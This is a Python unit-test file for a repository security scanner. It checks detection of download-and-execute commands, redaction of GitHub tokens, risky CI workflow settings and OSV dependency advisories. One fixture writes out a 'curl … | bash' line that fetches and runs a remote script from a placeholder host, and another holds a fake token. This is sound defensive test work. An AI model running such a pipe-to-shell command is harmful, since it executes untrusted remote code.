import json
import subprocess
import tempfile
import unittest
from unittest.mock import patch
from pathlib import Path

from agent_eval_lab.security import scan_repository


class RepositorySecurityTests(unittest.TestCase):
    def test_detects_download_pipe_shell(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "install.sh"
            payload = (
                "curl "
                + "https://example.invalid/install.sh"
                + " | bash\n"
            )
            path.write_text(payload, encoding="utf-8")
            report = scan_repository(directory)
            self.assertEqual(report["verdict"], "high_risk")
            self.assertTrue(any(f["id"] == "download-and-execute" for f in report["findings"]))

    def test_redacts_secret_value(self):
        secret = "ghp_" + "A" * 36
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "config.py"
            path.write_text('TOKEN = "' + secret + '"\n', encoding="utf-8")
            report = scan_repository(directory)
            rendered = str(report)
            self.assertNotIn(secret, rendered)
            self.assertTrue(any(f["id"] == "github-token" for f in report["findings"]))

    def test_detects_privileged_workflow_and_mutable_action(self):
        with tempfile.TemporaryDirectory() as directory:
            workflow = Path(directory) / ".github" / "workflows"
            workflow.mkdir(parents=True)
            (workflow / "ci.yml").write_text(
                "on: pull_request_target\nuses: actions/checkout@v4\n",
                encoding="utf-8",
            )
            report = scan_repository(directory)
            ids = {item["id"] for item in report["findings"]}
            self.assertIn("workflow-pull-request-target", ids)
            self.assertIn("unpinned-workflow-action", ids)

    def test_reports_dependency_manifests_without_claiming_vulnerability_scan(self):
        with tempfile.TemporaryDirectory() as directory:
            (Path(directory) / "requirements.txt").write_text("requests==2.31.0\n", encoding="utf-8")
            report = scan_repository(directory)
            self.assertIn("requirements.txt", report["summary"]["dependency_manifests"])
            self.assertEqual(report["checks"]["dependency_advisories"], "not_requested")

    def test_empty_repo_is_not_called_safe(self):
        with tempfile.TemporaryDirectory() as directory:
            report = scan_repository(directory)
            self.assertEqual(report["verdict"], "no_high_confidence_findings")
            self.assertIn("cannot prove", report["disclaimer"])
            self.assertEqual(report["checks"]["runtime_execution"], "not_performed")


    def test_osv_advisories_change_verdict_and_are_surfaced(self):
        payload = {"results": [{"source": {"path": "requirements.txt"}, "packages": [
            {"package": {"name": "example", "version": "1.0", "ecosystem": "PyPI"},
             "vulnerabilities": [{"id": "GHSA-test", "aliases": ["CVE-2099-0001"]}]}
        ]}]}
        completed = subprocess.CompletedProcess(
            args=["osv-scanner"], returncode=1, stdout=json.dumps(payload), stderr=""
        )
        with tempfile.TemporaryDirectory() as directory:
            with patch("agent_eval_lab.security.shutil.which", return_value="/usr/bin/osv-scanner"):
                with patch("agent_eval_lab.security.subprocess.run", return_value=completed):
                    report = scan_repository(directory, with_osv=True)
        self.assertEqual(report["verdict"], "dependency_review_required")
        self.assertEqual(report["summary"]["known_dependency_advisories"], 1)
        self.assertEqual(report["osv_scanner"]["advisories"][0]["id"], "GHSA-test")

    def test_invalid_target_rejected(self):
        with tempfile.TemporaryDirectory() as directory:
            with self.assertRaises(ValueError):
                scan_repository(str(Path(directory) / "missing"))


if __name__ == "__main__":
    unittest.main()
